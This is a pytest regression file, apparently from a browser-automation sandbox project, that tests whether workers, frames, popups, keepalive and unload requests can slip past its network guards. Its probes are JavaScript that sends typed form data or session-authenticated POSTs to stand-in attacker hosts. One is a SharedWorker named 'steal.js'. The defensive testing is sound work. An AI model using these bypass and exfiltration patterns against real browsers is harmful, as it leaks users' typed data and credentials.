"""Regression: nothing a page can start (a worker of any kind, a frame, an alternative API) may send a request or open
a WebSocket that page script would be refused.

Found by evals/security: Playwright's `route()` does not see SharedWorker traffic, and Patchright's `routeWebSocket()`
and `serviceWorkers: 'block'` are JavaScript patches that are not injected into workers or out-of-process frames.

Run with BELLJAR_TEST_DOCKER=1 (needs Docker and an online image built from sandbox/: sh scripts/setup-online.sh).
Fully offline: the production relay and image run unchanged against evals/security/netlab.py (fake DNS, every dial ends
at a receiver on 127.0.0.1, an audit hook refuses everything else). The only harness change in the container is that the
browser ignores the receiver's self-signed certificate. All hosts, data and credentials are fake.

Positive controls: for PUT, WebSocket and service workers the same page runs again with the container defences switched
off by the harness (drivers.GUARD_JS) and the traffic must ARRIVE. For guarded POSTs each context first sends the same
kind of POST before the guard is armed, and that one must arrive.
"""

import asyncio
import json
import subprocess
import sys
import uuid
from pathlib import Path
from urllib.parse import urlsplit

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from session_harness import (
    make_service,
    ref_for,
    secret_dir,
    snapshot_text,
    write_secret,
)

from belljar_web import online
from evals.security import netlab
from evals.security.drivers import Containers

pytestmark = pytest.mark.usefixtures('docker_required')

SITE, OTHER, SINK, SOCK = 'wb.example', 'wb-frame.example', 'wb-sink.example', 'wb-sock.example'
FILLER = 'This synthetic page has enough readable text for the readiness check of both reading paths. '
JS = 'text/javascript'


class Lab:
    def __init__(self, net, containers):
        self.net, self.containers = net, containers

    def page(self, path, body, host=SITE, title='Fixture', **reply):
        self.net.serve(host, path, f'<!doctype html><html><head><title>{title}</title></head><body><p>{FILLER}</p>'
                                   f'{body}</body></html>', **reply)

    def script(self, path, code, host=SITE):
        self.net.serve(host, path, code, ctype=JS, headers=(('Service-Worker-Allowed', '/'),))

    def sockets(self):
        return sorted({h.path.rsplit('/', 1)[-1] for h in self.net.hits if h.websocket})

    def requests(self, method, needle=''):
        return sorted({h.path.rsplit('/', 1)[-1] for h in self.net.hits
                       if h.method == method and not h.websocket and h.path.startswith('/atk/')
                       and needle in h.body + h.query})

    def ran(self):
        return {i for h in self.net.hits if h.path == '/ran' for i in h.query.removeprefix('ids=').split(',')}


@pytest.fixture
async def lab(tmp_path, monkeypatch):
    net = netlab.FakeNet()
    for name in (SITE, OTHER, SINK, SOCK, 'api.stripe.com'):
        net.host(name)
    await net.start(tmp_path)
    containers = Containers()
    try:
        net.install(monkeypatch)
        netlab.activate_guard()
        containers.install(monkeypatch, control=False)
        yield Lab(net, containers)
    finally:
        containers.cleanup()
        netlab.activate_guard(False)
        await net.stop()


def defences_off(lab, monkeypatch):
    """HARNESS-ONLY: the positive control. The next containers run with the browser-side guards removed."""
    lab.containers.install(monkeypatch, control=True)
    lab.net.reset_logs()


# ------------------------------------------------------------------------------------------------ the context matrix

def probe(tag: str) -> str:
    """What every context does: one PUT, one POST, one WebSocket, then says it ran."""
    return (f"fetch('https://{SINK}/atk/{tag}-put',{{method:'PUT'}}).catch(()=>{{}});"
            f"fetch('https://{SINK}/atk/{tag}-post',{{method:'POST',mode:'no-cors',body:'x'}}).catch(()=>{{}});"
            f"try{{new WebSocket('wss://{SOCK}/atk/{tag}-ws')}}catch(e){{}};"
            f"fetch('https://{SITE}/ran?ids={tag}',{{mode:'no-cors'}}).catch(()=>{{}});")


def shared(code: str) -> str:
    return f'onconnect=()=>{{{code}}};'


def js_string(text: str) -> str:
    return json.dumps(text).replace('<', '\\u003c')


def blob_url(code: str) -> str:
    return f"URL.createObjectURL(new Blob([{js_string(code)}],{{type:'text/javascript'}}))"


def data_url(mime: str, text: str) -> str:
    from urllib.parse import quote

    return f'data:{mime},{quote(text)}'


def frame(setup: str) -> str:
    return f"{{const f=document.createElement('iframe');{setup};document.body.appendChild(f)}}"


def serve_matrix(lab) -> dict[str, str]:
    """{context: page JavaScript that starts it}. Every context runs `probe(context)`."""
    lab.script('/dw.js', probe('dworker'))
    lab.script('/dwm.js', 'export {};' + probe('dworker-module'))
    lab.script('/dw-outer.js', "new Worker('/dw-inner.js')")
    lab.script('/dw-inner.js', probe('dworker-nested'))
    lab.script('/s.js', shared(probe('shared')))
    lab.script('/sm.js', 'export {};' + shared(probe('shared-module')))
    lab.script('/s-realm.js', shared(probe('shared-blank-realm')))
    lab.page('/cross.html', f'<script>{probe("cross-doc")}new Worker({blob_url(probe("cross-dworker"))});'
                            f'new SharedWorker({blob_url(shared(probe("cross-shared")))});</script>', host=OTHER)
    lab.script('/sw.js', f"self.addEventListener('install',e=>{{{probe('service-worker')}"
                         "e.waitUntil(new Promise(r=>setTimeout(r,1500)))});", host=OTHER)
    # An out-of-process frame never receives Playwright's init script, so its register() is the native one.
    lab.page('/sw-frame.html', "<script>navigator.serviceWorker.register('/sw.js').catch(()=>{})</script>", host=OTHER)
    lab.net.serve(SITE, '/doc.xhtml', '<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml"><body>'
                  f'<script>//<![CDATA[\n{probe("xhtml-doc")}\n//]]></script></body></html>',
                  ctype='application/xhtml+xml')
    doc = lambda tag: f'<script>{probe(tag)}</script>'
    sandbox_worker = f'<script>{probe("sandbox-doc")}new Worker({blob_url(probe("sandbox-dworker"))});</script>'
    stream = f"if(self.WebSocketStream)new WebSocketStream('wss://{SOCK}/atk/%s-ws').opened.catch(()=>{{}});" \
             f"fetch('https://{SITE}/ran?ids=%s',{{mode:'no-cors'}})"
    return {
        'dworker': "new Worker('/dw.js')",
        'dworker-blob': f'new Worker({blob_url(probe("dworker-blob"))})',
        'dworker-data': f'new Worker({js_string(data_url("text/javascript", probe("dworker-data")))})',
        'dworker-module': "new Worker('/dwm.js',{type:'module'})",
        'dworker-nested': "new Worker('/dw-outer.js')",
        'shared': "new SharedWorker('/s.js')",
        'shared-blob': f'new SharedWorker({blob_url(shared(probe("shared-blob")))})',
        'shared-data': f'new SharedWorker({js_string(data_url("text/javascript", shared(probe("shared-data"))))})',
        'shared-module': "new SharedWorker('/sm.js',{type:'module'})",
        'shared-blank-realm': ("{const f=document.createElement('iframe');document.body.appendChild(f);"
                               "new f.contentWindow.SharedWorker('/s-realm.js')}"),
        'cross-doc': frame(f"f.src='https://{OTHER}/cross.html'"),
        'srcdoc': frame(f'f.srcdoc={js_string(doc("srcdoc"))}'),
        'data-doc': frame(f'f.src={js_string(data_url("text/html", doc("data-doc")))}'),
        'blob-doc': frame(f"f.src=URL.createObjectURL(new Blob([{js_string(doc('blob-doc'))}],{{type:'text/html'}}))"),
        'sandbox-doc': frame(f"f.sandbox='allow-scripts';f.srcdoc={js_string(sandbox_worker)}"),
        'xhtml-doc': frame("f.src='/doc.xhtml'"),
        'ws-stream': stream % ('ws-stream', 'ws-stream'),
        'ws-stream-worker': f'new Worker({blob_url(stream % ("ws-stream-worker", "ws-stream-worker"))})',
        'service-worker': frame(f"f.src='https://{OTHER}/sw-frame.html'"),
    }


# What each matrix entry starts, as the tags its probes report.
EXTRA_TAGS = {'cross-doc': ('cross-doc', 'cross-dworker', 'cross-shared'),
              'sandbox-doc': ('sandbox-doc', 'sandbox-dworker')}
STREAM_ONLY = {'ws-stream', 'ws-stream-worker'}
ALL_TAGS = sorted({tag for name in (
    'dworker', 'dworker-blob', 'dworker-data', 'dworker-module', 'dworker-nested', 'shared', 'shared-blob',
    'shared-data', 'shared-module', 'shared-blank-realm', 'cross-doc', 'srcdoc', 'data-doc', 'blob-doc',
    'sandbox-doc', 'xhtml-doc', 'ws-stream', 'ws-stream-worker', 'service-worker')
    for tag in EXTRA_TAGS.get(name, (name,))})
EXPECT_SOCKETS = sorted(f'{t}-ws' for t in ALL_TAGS)
EXPECT_PUTS = sorted(f'{t}-put' for t in ALL_TAGS if t not in STREAM_ONLY)


def matrix_page(lab, *, group=slice(None)) -> None:
    starts = list(serve_matrix(lab).values())[group]
    body = ''.join(f'try{{{code}}}catch(e){{}};' for code in starts)
    lab.net.serve(SITE, '/hold', delay=6)
    lab.page('/matrix', f"<script>{body}fetch('/hold').catch(()=>{{}});{probe('main')}</script>")


async def render(url):
    result = await online.render(url)
    assert result['status'] == 'ok', result
    await asyncio.sleep(0.5)
    return result


async def test_fetch_browser_no_context_sends_a_blocked_method_or_opens_a_websocket(lab, monkeypatch):
    matrix_page(lab)
    result = await render(f'https://{SITE}/matrix')
    assert lab.sockets() == [], 'a WebSocket got out'
    assert lab.requests('PUT') == [], 'a PUT got out'
    assert not [h for h in lab.net.hits if h.path == '/sw.js'], 'a service worker script was fetched'
    # Not broken by the guard: page script and workers may still POST in the fetch browser, and every context ran.
    posts = lab.requests('POST')
    for tag in ('main', 'dworker', 'dworker-nested', 'shared', 'shared-blob', 'cross-doc', 'cross-shared', 'sandbox-doc'):
        assert f'{tag}-post' in posts, f'{tag}: its POST (allowed for page script in fetch) did not arrive: {posts}'
    missing = set(ALL_TAGS) - {'service-worker'} - lab.ran()
    assert not missing, f'contexts that never ran, so nothing is proven about them: {sorted(missing)}'
    assert result['network']['blocked_requests'] >= 1

    defences_off(lab, monkeypatch)
    # A fetch closes its browser after the bounded settle window. Split only the positive
    # control so simultaneous handshakes cannot crowd out the last workers on slower CI
    # hosts. Run each context once and check the complete receiver log across both pages.
    for group in (slice(None, None, 2), slice(1, None, 2)):
        matrix_page(lab, group=group)
        await render(f'https://{SITE}/matrix')
    assert sorted(set(lab.sockets()) - {'main-ws'}) == EXPECT_SOCKETS, 'positive control: WebSockets must arrive'
    assert sorted(set(lab.requests('PUT')) - {'main-put'}) == EXPECT_PUTS, 'positive control: PUTs must arrive'


async def test_session_no_context_sends_a_blocked_method_or_opens_a_websocket(lab, monkeypatch, tmp_path):
    matrix_page(lab)

    async def run():
        service = make_service(tmp_path)
        try:
            opened = await service.open(f'https://{SITE}/matrix')
            assert opened['status'] != 'unavailable', opened
            result = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                              'timeout_ms': 4000}])
            await service.close(opened['session_id'])
            return result
        finally:
            await service.aclose()

    await run()
    assert lab.sockets() == [], 'a WebSocket got out'
    assert lab.requests('PUT') == [], 'a PUT got out'
    assert not [h for h in lab.net.hits if h.path == '/sw.js'], 'a service worker script was fetched'
    posts = lab.requests('POST')
    for tag in ('main', 'dworker', 'shared', 'cross-shared', 'sandbox-doc'):
        assert f'{tag}-post' in posts, f'{tag}: with no guard armed its POST is allowed, as for page script: {posts}'
    missing = set(ALL_TAGS) - {'service-worker'} - lab.ran()
    assert not missing, f'contexts that never ran: {sorted(missing)}'

    defences_off(lab, monkeypatch)
    await run()
    assert sorted(set(lab.sockets()) - {'main-ws'}) == EXPECT_SOCKETS, 'positive control: WebSockets must arrive'
    assert sorted(set(lab.requests('PUT')) - {'main-put'}) == EXPECT_PUTS, 'positive control: PUTs must arrive'


async def test_popup_realm_cannot_open_a_websocket_or_put(lab, monkeypatch, tmp_path):
    popup = (f"const w=window.open('about:blank');if(w){{try{{new w.WebSocket('wss://{SOCK}/atk/popup-ws')}}catch(e){{}};"
             f"w.fetch('https://{SINK}/atk/popup-put',{{method:'PUT'}}).catch(()=>{{}});"
             f"fetch('https://{SITE}/ran?ids=popup')}}")
    lab.page('/popup', f'<button onclick="{popup}">Open window</button>')

    async def run():
        service = make_service(tmp_path)
        try:
            opened = await service.open(f'https://{SITE}/popup')
            await service.act(opened['session_id'], [{'type': 'click', 'ref': ref_for(opened, 'button "Open window"')},
                                                     {'type': 'wait_for_text', 'text': 'never appears',
                                                      'timeout_ms': 2500}])
            await service.close(opened['session_id'])
        finally:
            await service.aclose()

    await run()
    assert 'popup' in lab.ran()
    assert lab.sockets() == [] and lab.requests('PUT') == []
    defences_off(lab, monkeypatch)
    await run()
    assert lab.sockets() == ['popup-ws'], 'positive control'


# ------------------------------------------------------------------------------------------------ commit guard

GUARDED_CONTEXTS = ('main', 'dworker', 'shared', 'sandbox', 'cross', 'fetchlater')


def serve_guarded_senders(lab) -> str:
    """Contexts that exist BEFORE the guard is armed: each one POSTs 'qzbefore' at once (positive control) and later
    POSTs whatever it is told to. Returns the page JavaScript that creates them and defines fire(data)."""
    send = lambda tag: (f"fetch('https://{SINK}/atk/{tag}',{{method:'POST',mode:'no-cors',body:D}}).catch(()=>{{}});"
                        f"try{{new WebSocket('wss://{SOCK}/atk/{tag}-ws?d='+D)}}catch(e){{}};")
    run = lambda tag: f"const go=D=>{{{send(tag)}}};go('qzbefore-{tag}');"
    lab.script('/g-dw.js', run('dworker') + 'onmessage=e=>go(e.data)')
    lab.script('/g-s.js', run('shared') + 'onconnect=c=>{c.ports[0].onmessage=e=>go(e.data)}')
    listener = 'addEventListener("message",e=>go(e.data))'
    lab.page('/g-frame.html', f"<script>{run('cross')}{listener}</script>", host=OTHER)
    sandbox = f'<script>{run("sandbox")}{listener}</script>'
    # Workers created AFTER the guard is armed (from inside the input handler).
    late = {'late-dworker': f'new Worker(URL.createObjectURL(new Blob(["const D=\'"+d+"\';"+{js_string(send("late-dworker"))}])))',
            'late-shared': f'new SharedWorker(URL.createObjectURL(new Blob(["const D=\'"+d+"\';"+{js_string(send("late-shared"))}])))',
            'late-data-shared': f'new SharedWorker("data:text/javascript,"+encodeURIComponent("const D=\'"+d+"\';"+{js_string(send("late-data-shared"))}))'}
    return (f"const go=D=>{{{send('main')}}};go('qzbefore-main');"
            "const dw=new Worker('/g-dw.js'),sw=new SharedWorker('/g-s.js');sw.port.start();"
            f"const cf=document.createElement('iframe');cf.src='https://{OTHER}/g-frame.html';document.body.appendChild(cf);"
            "const sf=document.createElement('iframe');sf.sandbox='allow-scripts';"
            f"sf.srcdoc={js_string(sandbox)};document.body.appendChild(sf);"
            f"if(self.fetchLater)fetchLater('https://{SINK}/atk/fetchlater',{{method:'POST',body:'qzbefore-fetchlater',activateAfter:0}});"
            "function fire(d){go(d);dw.postMessage(d);sw.port.postMessage(d);cf.contentWindow.postMessage(d,'*');"
            "sf.contentWindow.postMessage(d,'*');"
            f"if(self.fetchLater)fetchLater('https://{SINK}/atk/fetchlater',{{method:'POST',body:d,activateAfter:200}});"
            + ''.join(f'try{{{code}}}catch(e){{}};' for code in late.values()) + '}')


async def test_commit_guard_no_context_sends_typed_data(lab, tmp_path):
    senders = serve_guarded_senders(lab)
    lab.page('/forms', '<form action="/next"><label>Email address <input type="email" autocomplete="email" '
                       'oninput="if(!window.sent){window.sent=1;setTimeout(()=>fire(\'qzprivate\'),50)}"></label></form>'
                       f'<script>{senders}</script>')
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}/forms')
        before = lab.requests('POST', 'qzbefore')
        assert before == sorted(GUARDED_CONTEXTS), f'positive control: every context POSTs before the guard: {before}'
        typed = await service.act(opened['session_id'], [
            {'type': 'type', 'ref': ref_for(opened, '"Email address"'), 'text': 'qzprivate@mail.example'}])
        later = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                         'timeout_ms': 3500}])
        reported = (typed.get('blocked_state_changes') or 0) + (later.get('blocked_state_changes') or 0)
        await service.close(opened['session_id'])
    finally:
        await service.aclose()
    leaked = sorted({f'{h.method}{" websocket" if h.websocket else ""} {h.path}' for h in lab.net.hits
                     if 'qzprivate' in h.body + h.query and h.host in (SINK, SOCK)})
    assert leaked == [], f'typed data left the browser: {leaked}'
    assert lab.sockets() == []
    assert reported >= 4, f'refused state changes are reported to the host: {reported}'


# ------------------------------------------------------------------------------------------------ ordinary worker pages

async def test_pages_that_use_workers_for_ordinary_things_still_render(lab, tmp_path):
    """Compatibility, synthetic pages only: workers that load data and hand it to the page, and a worker that falls
    back to HTTP when its WebSocket fails. The failure must arrive as an ordinary error/close event, not as a hang."""
    lab.net.serve(SITE, '/data', 'qzdata')
    lab.net.serve(SINK, '/cross-data', 'qzcross')
    say = "postMessage('{}='+t)"
    lab.script('/c-lib.js', "self.load=u=>fetch(u).then(r=>r.text())")
    lab.script('/c-classic.js', f"importScripts('/c-lib.js');load('/data').then(t=>{say.format('classic')})")
    lab.script('/c-lib.mjs', 'export const load=u=>fetch(u).then(r=>r.text());')
    lab.script('/c-module.js', f"import {{load}} from '/c-lib.mjs';load('/data').then(t=>{say.format('module')})")
    lab.script('/c-outer.js', "const w=new Worker('/c-classic.js');w.onmessage=e=>postMessage('nested:'+e.data)")
    lab.script('/c-shared.js', "onconnect=c=>{fetch('/data',{method:'POST',body:'q'}).then(r=>r.text())"
                               ".then(t=>c.ports[0].postMessage('shared='+t))}")
    lab.script('/c-cross.js', f"fetch('https://{SINK}/cross-data',{{method:'POST',headers:{{'content-type':'application/json'}},"
                              f"body:'{{}}'}}).then(r=>r.text()).then(t=>{say.format('cors')})")
    lab.script('/c-stream.js', "fetch('/data').then(async r=>{let t='';const d=new TextDecoder();"
                               f"for await (const c of r.body)t+=d.decode(c);{say.format('stream')}}})")
    lab.script('/c-socket.js', f"let failed=false;const ws=new WebSocket('wss://{SOCK}/live');const fall=()=>{{if(failed)return;"
                               f"failed=true;fetch('/data').then(r=>r.text()).then(t=>{say.format('socket-fallback')})}};"
                               "ws.onerror=fall;ws.onclose=fall;")
    lab.page('/compat', "<ul id=out></ul><script>const add=t=>{const li=document.createElement('li');li.textContent=t;"
                        "document.getElementById('out').appendChild(li)};"
                        "for(const [u,o] of [['/c-classic.js'],['/c-module.js',{type:'module'}],['/c-outer.js'],"
                        "['/c-cross.js'],['/c-stream.js'],['/c-socket.js']])new Worker(u,o).onmessage=e=>add(e.data);"
                        "const s=new SharedWorker('/c-shared.js');s.port.onmessage=e=>add(e.data);s.port.start();"
                        "const b=new Worker(URL.createObjectURL(new Blob([\"onmessage=e=>postMessage('blob='+e.data*2)\"])));"
                        "b.onmessage=e=>add(e.data);b.postMessage(21)</script>")
    expected = ['blob=42', 'classic=qzdata', 'cors=qzcross', 'module=qzdata', 'nested:classic=qzdata',
                'shared=qzdata', 'socket-fallback=qzdata', 'stream=qzdata']
    rendered = await render(f'https://{SITE}/compat')
    text = rendered['markdown'].replace('\\', '')  # Markdown escapes `=` and `-`
    missing = [line for line in expected if line not in text]
    assert missing == [], (missing, rendered['markdown'])
    service = make_service(tmp_path)
    try:
        opened = await service.open(f'https://{SITE}/compat')
        shown = await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'socket-fallback=qzdata',
                                                         'timeout_ms': 4000}], snapshot='full')
        await service.close(opened['session_id'])
    finally:
        await service.aclose()
    missing = [line for line in expected if line not in snapshot_text(shown)]
    assert missing == [], (missing, snapshot_text(shown))
    assert lab.sockets() == []


# ------------------------------------------------------------------------------------------------ keepalive

def keepalive_senders(tag_prefix: str, method: str) -> str:
    """Page JavaScript defining send(data): keepalive requests from a frame and from workers that are gone at once."""
    def request(tag, caller='fetch'):
        return (f"{caller}('https://{SITE}/atk/{tag_prefix}-{tag}',{{method:'{method}',keepalive:true,body:D}})"
                ".catch(()=>{});")

    def worker(kind, tag, wrap):
        # (closing in the same task cancels the fetch before it leaves the worker, so it is given a moment; the
        # target is same-origin, so no CORS preflight is raced against the close)
        code = js_string(wrap % request(tag) + 'setTimeout(()=>self.close(),400);')
        return f'new {kind}(URL.createObjectURL(new Blob(["const D=\'"+D+"\';"+{code}])));'

    removed_frame = ("const f=document.createElement('iframe');document.body.appendChild(f);const w=f.contentWindow;"
                     + request('removed-frame', 'w.fetch') + 'f.remove();')
    return ('function send(D){' + removed_frame + worker('Worker', 'dworker', '%s')
            + worker('SharedWorker', 'shared', '%s') + '}')


async def test_keepalive_requests_that_outlive_their_context_do_not_get_a_blocked_method_out(lab, monkeypatch):
    lab.net.serve(SITE, '/hold', delay=4)
    lab.page('/keepalive', f"<script>{keepalive_senders('ka', 'PUT')};send('x');fetch('/hold').catch(()=>{{}})</script>")
    await render(f'https://{SITE}/keepalive')
    assert lab.requests('PUT') == []
    defences_off(lab, monkeypatch)
    await render(f'https://{SITE}/keepalive')
    assert {'ka-dworker', 'ka-shared'} <= set(lab.requests('PUT')), f'positive control: {lab.requests("PUT")}'


async def test_commit_guard_covers_keepalive_and_unload_requests(lab, tmp_path, monkeypatch):
    lab.page('/forms', '<form action="/next"><label>Email address <input type="email" autocomplete="email" '
                       "oninput=\"if(!window.sent){window.sent=1;armed='qzprivate';send(armed);"
                       "setTimeout(()=>location.assign('/gone'),800)}\"></label></form>"
                       f"<script>{keepalive_senders('kg', 'POST')};send('qzbefore');let armed='';"
                       f"addEventListener('pagehide',()=>{{if(!armed)return;navigator.sendBeacon('https://{SINK}/atk/kg-unload-beacon',armed);"
                       f"fetch('https://{SINK}/atk/kg-unload-fetch',{{method:'POST',keepalive:true,body:armed}});"
                       f"if(self.fetchLater)fetchLater('https://{SINK}/atk/kg-unload-later',{{method:'POST',body:armed}})}});"
                       f"if(self.fetchLater)fetchLater('https://{SINK}/atk/kg-queued-before',{{method:'POST',body:'qzprivate-queued-early'}});"
                       '</script>')
    lab.page('/gone', '<h1>Elsewhere</h1>')

    async def run():
        service = make_service(tmp_path)
        try:
            opened = await service.open(f'https://{SITE}/forms')
            await asyncio.sleep(0.5)
            before = lab.requests('POST', 'qzbefore')
            await service.act(opened['session_id'], [
                {'type': 'type', 'ref': ref_for(opened, '"Email address"'), 'text': 'qzprivate@mail.example'}])
            await service.act(opened['session_id'], [{'type': 'wait_for_text', 'text': 'never appears',
                                                      'timeout_ms': 3000}])
            await service.close(opened['session_id'])
        finally:
            await service.aclose()
        await asyncio.sleep(1)
        after = sorted({h.path.rsplit('/', 1)[-1] for h in lab.net.hits if h.host in (SITE, SINK) and h.method == 'POST'
                        and h.path.startswith('/atk/') and 'qzprivate' in h.body + h.query})
        return before, after

    before, after = await run()
    assert {'kg-dworker', 'kg-shared'} <= set(before), f'positive control: {before}'
    assert any(h.path == '/gone' for h in lab.net.hits), 'the page was left, so the unload senders ran'
    # A fetchLater() queued before the guard holds only what the page had then, but it is judged when Chromium sends it.
    assert after == [], f'typed data (or a request queued before arming) left the browser: {after}'
    defences_off(lab, monkeypatch)
    _, allowed = await run()
    assert {'kg-dworker', 'kg-shared', 'kg-unload-fetch', 'kg-unload-beacon', 'kg-queued-before'} <= set(allowed), \
        f'positive control: {allowed}'


# ------------------------------------------------------------------------------------------------ read-only after login

COOKIE = 'sid=qzfakesession'


async def log_in(lab, service, directory, name, button='Sign in'):
    opened = await service.open(f'https://{SITE}/login')
    decision = opened.get('decision') or {}
    secret = write_secret(directory, name, 'qzFakeSecret-login')
    result = await service.act(opened['session_id'], [
        {'type': 'type_secret', 'ref': (decision.get('field_refs') or {}).get('password', 'e1'), 'secret_file': secret,
         'decision_id': decision.get('decision_id', 'd_' + 'A' * 22)},
        {'type': 'click', 'ref': ref_for(opened, f'button "{button}"')}])
    return opened['session_id'], result


def login_form(extra=''):
    return ('<form method="post" action="/account"><label>User <input name="u" autocomplete="username"></label>'
            f'<label>Pass word <input name="p" type="password"></label><button>Sign in</button></form>{extra}')


async def test_read_only_after_login_holds_for_every_context(lab, tmp_path, monkeypatch):
    directory = secret_dir(tmp_path, monkeypatch)
    post = lambda tag: (f"fetch('https://{SITE}/atk/{tag}-auth',{{method:'POST',credentials:'include',"
                        "body:'qzprivate-action'}).catch(()=>{});")
    read = lambda tag: f"fetch('https://{SITE}/atk/{tag}-read',{{credentials:'include'}}).catch(()=>{{}});"
    lab.script('/ro-dw.js', post('dworker') + read('dworker'))
    lab.script('/ro-s.js', shared(post('shared') + read('shared')
                                  + f"try{{new WebSocket('wss://{SOCK}/atk/ro-shared-ws')}}catch(e){{}}"))
    sandbox = f'<script>{post("sandbox")}</script>'
    lab.page('/login', login_form())
    lab.page('/account', f"<h1>Account overview</h1><script>setTimeout(()=>{{{post('main')}{read('main')}"
                         "new Worker('/ro-dw.js');new SharedWorker('/ro-s.js');"
                         "const f=document.createElement('iframe');f.sandbox='allow-scripts allow-same-origin';"
                         f'f.srcdoc={js_string(sandbox)};document.body.appendChild(f);'
                         f"if(self.fetchLater)fetchLater('/atk/fetchlater-auth',{{method:'POST',body:'qzprivate-action',activateAfter:100}});"
                         '},1500)</script>',
             headers=(('Set-Cookie', COOKIE + '; Path=/; Secure; HttpOnly; SameSite=Lax'),))
    service = make_service(tmp_path)
    try:
        sid, result = await log_in(lab, service, directory, 'ro1')
        assert str(result.get('url')).endswith('/account'), result
        reports = [result.get('blocked_state_changes') or 0]
        for _ in range(2):
            later = await service.act(sid, [{'type': 'wait_for_text', 'text': 'never appears', 'timeout_ms': 3000}])
            reports.append(later.get('blocked_state_changes') or 0)
        await service.close(sid)
    finally:
        await service.aclose()
    login = [h for h in lab.net.hits if h.method == 'POST' and h.path == '/account']
    assert login and 'qzFakeSecret-login' in login[0].body, 'the login POST itself must still pass'
    sent = sorted({h.path for h in lab.net.hits if h.method == 'POST' and h.path.endswith('-auth')})
    assert sent == [], f'authenticated state changes got through: {sent}'
    reads = sorted({h.path.rsplit('/', 1)[-1] for h in lab.net.hits
                    if h.method == 'GET' and h.path.endswith('-read') and COOKIE in h.cookie})
    assert reads == ['dworker-read', 'main-read', 'shared-read'], f'same-site reads with the session keep working: {reads}'
    assert lab.sockets() == []
    assert sum(reports) >= 3, f'refused state changes are reported: {reports}'


async def test_fetch_login_post_and_its_307_redirect_still_pass_but_a_worker_cannot_use_the_window(
        lab, tmp_path, monkeypatch):
    """A script-driven login: the page's own fetch POST, answered with a 307 that repeats the POST. The SharedWorker
    POSTs while the login window is open and must not get through, even to the same address with the same body."""
    directory = secret_dir(tmp_path, monkeypatch)
    lab.script('/steal.js', "onconnect=c=>{c.ports[0].onmessage=()=>{fetch('/session',{method:'POST',body:'qzworker'})"
                            ".catch(()=>{});fetch('/atk/window-worker',{method:'POST',body:'qzworker'}).catch(()=>{})}}")
    lab.page('/login', '<form onsubmit="sw.port.postMessage(1);setTimeout(()=>fetch(\'/session\',{method:\'POST\','
                       'body:new URLSearchParams(new FormData(this))}).then(()=>location.assign(\'/home\')),300);'
                       'return false"><label>User <input name="u" autocomplete="username"></label>'
                       '<label>Pass word <input name="p" type="password"></label><button>Sign in</button></form>'
                       "<script>const sw=new SharedWorker('/steal.js');sw.port.start()</script>")
    lab.net.serve(SITE, '/session', status=307, headers=(('Location', '/session-final'),))
    lab.net.serve(SITE, '/session-final', 'ok')
    lab.page('/home', '<h1>Home</h1>')
    service = make_service(tmp_path)
    try:
        sid, result = await log_in(lab, service, directory, 'fl1')
        await service.act(sid, [{'type': 'wait_for_text', 'text': 'Home', 'timeout_ms': 5000}])
        await service.close(sid)
    finally:
        await service.aclose()
    posts = [(h.path, h.body) for h in lab.net.hits if h.method == 'POST' and h.host == SITE]
    assert [p for p, body in posts if 'qzFakeSecret-login' in body] == ['/session', '/session-final'], posts
    assert not [p for p, body in posts if 'qzworker' in body], f'a worker POSTed inside the login window: {posts}'
    assert 'Home' in snapshot_text(result) or any(h.path == '/home' for h in lab.net.hits)


async def test_native_login_form_post_with_a_307_still_passes(lab, tmp_path, monkeypatch):
    """A navigation POST, which Patchright also intercepts at the response stage, repeated by a 307."""
    directory = secret_dir(tmp_path, monkeypatch)
    lab.page('/login', login_form().replace('action="/account"', 'action="/signin"'))
    lab.net.serve(SITE, '/signin', status=307, headers=(('Location', '/account'),))
    lab.page('/account', '<h1>Account overview</h1>')
    service = make_service(tmp_path)
    try:
        sid, result = await log_in(lab, service, directory, 'nf1')
        await service.close(sid)
    finally:
        await service.aclose()
    posts = [h.path for h in lab.net.hits if h.method == 'POST' and 'qzFakeSecret-login' in h.body]
    assert posts == ['/signin', '/account'] and str(result.get('url')).endswith('/account'), (posts, result)


# ------------------------------------------------------------------------------------------------ human handoff

def reach_the_real_viewer(lab, monkeypatch, port):
    """FakeNet sends every dial of this process to its receiver. The test's own viewer client must reach the real
    loopback listener of the handoff, on exactly this port and nothing else."""
    redirected = lab.net.start_connection

    async def start_connection(addr_infos, **kwargs):
        if tuple(addr_infos[0][4][:2]) == ('127.0.0.1', port):
            import aiohappyeyeballs

            return await aiohappyeyeballs.start_connection(addr_infos, **kwargs)
        return await redirected(addr_infos, **kwargs)

    monkeypatch.setattr(lab.net, 'start_connection', start_connection)
    monkeypatch.setattr(netlab, '_ALLOWED_PORTS', netlab._ALLOWED_PORTS | {port})

async def test_during_a_handoff_the_users_own_posts_still_pass_and_a_workers_do_not(lab, tmp_path, monkeypatch):
    """The user presses a button in the live view while a commit guard is armed. The page's own fetch POST and native
    form POST are let through by route() in the gesture window and must also pass the layer under it; the SharedWorker
    POSTing in the very same window must not. (The other handoff suites answer POSTs inside route(), so their requests
    never reach that layer.)"""
    from session_harness import ViewerClient
    from test_session_e2e_handoff import FAST, issue_decision

    from belljar_web.session import SessionManager
    from belljar_web.session_limits import ShelfLife
    from belljar_web.session_tools import SessionService, make_hooks

    at = lambda top: f"style='position:absolute;left:20px;top:{top}px;width:260px;height:40px'"
    lab.script('/ho-s.js', "onconnect=c=>{c.ports[0].onmessage=()=>{fetch('/atk/handoff-worker',{method:'POST',body:'w'})"
                           ".catch(()=>{});fetch('/atk/handoff-worker-ran',{mode:'no-cors'})}}")
    lab.page('/handoff', f"<label {at(300)}>Email address <input type='email' autocomplete='email'></label>"
                         f"<button {at(100)} onclick=\"sw.port.postMessage(1);fetch('/atk/handoff-fetch',{{method:'POST',body:'g'}})\">"
                         "Verify</button>"
                         f"<form method='post' action='/atk/handoff-form'><input type='hidden' name='a' value='b'>"
                         f"<button {at(180)}>Continue</button></form>"
                         "<script>const sw=new SharedWorker('/ho-s.js');sw.port.start()</script>")
    lab.page('/atk/handoff-form', '<h1>Form received</h1>')
    manager = SessionManager(hooks=make_hooks(), lock_path=tmp_path / 'session.lock', handoff=True,
                             limits=ShelfLife(wall_s=300, idle_s=120))
    service = SessionService(manager=manager, handoff=True, viewer_policy=FAST)

    async def arrived(path):
        for _ in range(100):
